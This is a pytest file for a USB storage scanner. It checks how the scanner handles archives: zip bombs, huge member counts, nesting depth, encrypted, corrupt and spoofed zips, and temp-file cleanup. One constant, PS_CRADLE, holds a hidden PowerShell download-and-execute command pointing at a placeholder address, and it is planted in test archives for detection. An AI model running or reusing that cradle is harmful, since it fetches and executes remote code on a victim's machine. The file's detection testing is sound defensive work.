"""Bounded archive inspection: bombs, huge member counts, nesting, encryption, corruption, temp cleanup."""

from __future__ import annotations

import io
import tarfile
import tempfile
import time
import tracemalloc
import zipfile
from pathlib import Path

import pytest

from usb_analyzer.storage_scanner.analyzer import ScanLimits
from usb_analyzer.storage_scanner.scanner import scan_path
from usb_analyzer.storage_scanner.signatures import SignatureEngine

EICAR = b"X5O!P%@AP[4\\PZX54(P^)7CC)7}$" + b"EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*"
PS_CRADLE = b"powershell -w hidden -c \"IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.7/a')\""


def _limits(**overrides: object) -> ScanLimits:
    base: dict[str, object] = {"authenticode_check": False, "host_av_enabled": False}
    base.update(overrides)
    return ScanLimits(**base)  # type: ignore[arg-type]


def _zip(members: dict[str, bytes], compression: int = zipfile.ZIP_DEFLATED) -> bytes:
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", compression=compression) as zf:
        for name, data in members.items():
            zf.writestr(name, data)
    return buf.getvalue()


def _scan_one(tmp_path: Path, name: str, data: bytes, **limits: object):  # type: ignore[no-untyped-def]
    (tmp_path / name).write_bytes(data)
    return scan_path(tmp_path, signature_engine=SignatureEngine(), limits=_limits(**limits)).files[0]


def test_zip_bomb_is_flagged_without_materializing(tmp_path: Path) -> None:
    bomb = _zip({"payload.txt": b"\x00" * (200 * 1024 * 1024)})  # ~200 KiB compressed, ratio ~1000
    assert len(bomb) < 1024 * 1024
    tracemalloc.start()
    started = time.monotonic()
    finding = _scan_one(tmp_path, "bomb.zip", bomb)
    elapsed = time.monotonic() - started
    _cur, peak = tracemalloc.get_traced_memory()
    tracemalloc.stop()
    assert "zip_bomb_blocked" in finding.flags
    assert finding.classification == "suspicious"
    assert finding.coverage["complete"] is False
    assert peak < 64 * 1024 * 1024
    assert elapsed < 30


def test_tar_with_100k_members_is_bounded(tmp_path: Path) -> None:
    target = tmp_path / "many.tar"
    with tarfile.open(target, "w") as tf:
        info = tarfile.TarInfo("x")
        for i in range(100_000):
            info.name = f"d/{i}.txt"
            info.size = 0
            tf.addfile(info, io.BytesIO(b""))
    tracemalloc.start()
    res = scan_path(tmp_path, signature_engine=SignatureEngine(), limits=_limits(archive_max_members=512))
    _cur, peak = tracemalloc.get_traced_memory()
    tracemalloc.stop()
    finding = res.files[0]
    assert "archive_limit_exceeded" in finding.flags
    assert finding.coverage["complete"] is False
    assert finding.classification not in ("clean", "excluded")
    assert peak < 48 * 1024 * 1024


def test_malicious_member_in_zip_is_attributed(tmp_path: Path) -> None:
    finding = _scan_one(tmp_path, "docs.zip", _zip({"readme.txt": b"hello", "inner/run.ps1": PS_CRADLE}))
    match = next(m for m in finding.yara_matches if m["rule"] == "PowerShell_Download_Cradle")
    assert match["archive_member"].endswith("inner/run.ps1")
    assert finding.classification == "suspicious"
    assert finding.coverage["complete"] is True


def test_nested_archive_depth_limit(tmp_path: Path) -> None:
    data = _zip({"run.ps1": PS_CRADLE})
    for level in range(5):
        data = _zip({f"level{level}.zip": data}, compression=zipfile.ZIP_STORED)
    finding = _scan_one(tmp_path, "nested.zip", data, archive_max_depth=3)
    assert "archive_limit_exceeded" in finding.flags
    assert finding.coverage["complete"] is False
    assert any("depth" in g for g in finding.coverage["gaps"])
    assert finding.classification not in ("clean", "excluded")

    shallow = _zip({"level0.zip": _zip({"run.ps1": PS_CRADLE})})
    (tmp_path / "nested.zip").unlink()
    finding2 = _scan_one(tmp_path, "shallow.zip", shallow, archive_max_depth=3)
    assert any(m["rule"] == "PowerShell_Download_Cradle" for m in finding2.yara_matches)


def _mark_encrypted(data: bytes) -> bytes:
    raw = bytearray(data)
    for sig, off in ((b"PK\x03\x04", 6), (b"PK\x01\x02", 8)):
        start = 0
        while (idx := raw.find(sig, start)) != -1:
            raw[idx + off] |= 0x01
            start = idx + 4
    return bytes(raw)


def test_encrypted_zip_is_unable_to_scan(tmp_path: Path) -> None:
    finding = _scan_one(tmp_path, "secret.zip", _mark_encrypted(_zip({"a.txt": b"hidden"})))
    assert "encrypted_archive_unscannable" in finding.flags
    assert finding.classification == "unable_to_scan"
    assert finding.coverage["complete"] is False


def test_corrupt_zip_is_unable_to_scan(tmp_path: Path) -> None:
    good = _zip({"a.txt": b"hello world " * 100})
    corrupt = good[:30] + b"\xff" * 40 + good[70:]  # damage the member's compressed data
    finding = _scan_one(tmp_path, "broken.zip", corrupt)
    assert finding.classification == "unable_to_scan"
    assert finding.coverage["complete"] is False

    truncated = _scan_one(tmp_path, "trunc.zip", good[: len(good) // 2])
    assert truncated.classification == "unable_to_scan"


def test_spoofed_central_directory_count_is_rejected_before_parsing(tmp_path: Path) -> None:
    good = bytearray(_zip({"a.txt": b"x"}))
    eocd = good.rfind(b"PK\x05\x06")
    good[eocd + 8 : eocd + 12] = (0xFFFF).to_bytes(2, "little") * 2  # claim 65535 entries
    finding = _scan_one(tmp_path, "spoof.zip", bytes(good), archive_max_central_directory_entries=1000)
    # Raw container bytes were scanned but the members were not enumerated: honest partial coverage.
    assert finding.classification == "partially_scanned"
    assert finding.coverage["complete"] is False
    assert any("not enumerated" in g for g in finding.coverage["gaps"])


def test_nested_archive_temp_files_are_cleaned_up(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    spool_dir = tmp_path / "tmp"
    spool_dir.mkdir()
    scan_root = tmp_path / "vol"
    scan_root.mkdir()
    monkeypatch.setattr(tempfile, "tempdir", str(spool_dir))
    big_inner = _zip({"blob.bin": bytes(range(256)) * 40_000, "run.ps1": PS_CRADLE})  # > spool threshold
    (scan_root / "outer.zip").write_bytes(_zip({"inner.zip": big_inner}, compression=zipfile.ZIP_STORED))
    (scan_root / "bad.zip").write_bytes(_zip({"inner.zip": big_inner[: len(big_inner) // 2]}, compression=zipfile.ZIP_STORED))
    res = scan_path(scan_root, signature_engine=SignatureEngine(), limits=_limits())
    by_name = {f.path: f for f in res.files}
    assert any(m["rule"] == "PowerShell_Download_Cradle" for m in by_name["outer.zip"].yara_matches)
    assert by_name["bad.zip"].classification not in ("clean", "excluded")
    assert list(spool_dir.iterdir()) == []


def test_tar_gz_member_is_scanned(tmp_path: Path) -> None:
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode="w:gz") as tf:
        info = tarfile.TarInfo("scripts/run.ps1")
        info.size = len(PS_CRADLE)
        tf.addfile(info, io.BytesIO(PS_CRADLE))
    finding = _scan_one(tmp_path, "bundle.tar.gz", buf.getvalue())
    assert any(m["rule"] == "PowerShell_Download_Cradle" for m in finding.yara_matches)
    assert finding.classification == "suspicious"


def test_zip64_locator_corrupt_bounds_does_not_crash(tmp_path: Path) -> None:
    good = bytearray(_zip({"a.txt": b"hello world"}))
    eocd = good.rfind(b"PK\x05\x06")
    assert eocd != -1
    # Insert a forged ZIP64 EOCD locator pointing far beyond file bounds right before EOCD
    forged_loc = b"PK\x06\x07" + b"\xff" * 16
    malformed = bytes(good[:eocd]) + forged_loc + bytes(good[eocd:])
    finding = _scan_one(tmp_path, "zip64_oob.zip", malformed)
    assert finding.classification in ("unable_to_scan", "partially_scanned", "clean", "suspicious")
    assert not any("unexpected" in n.lower() for n in finding.scan_notes)
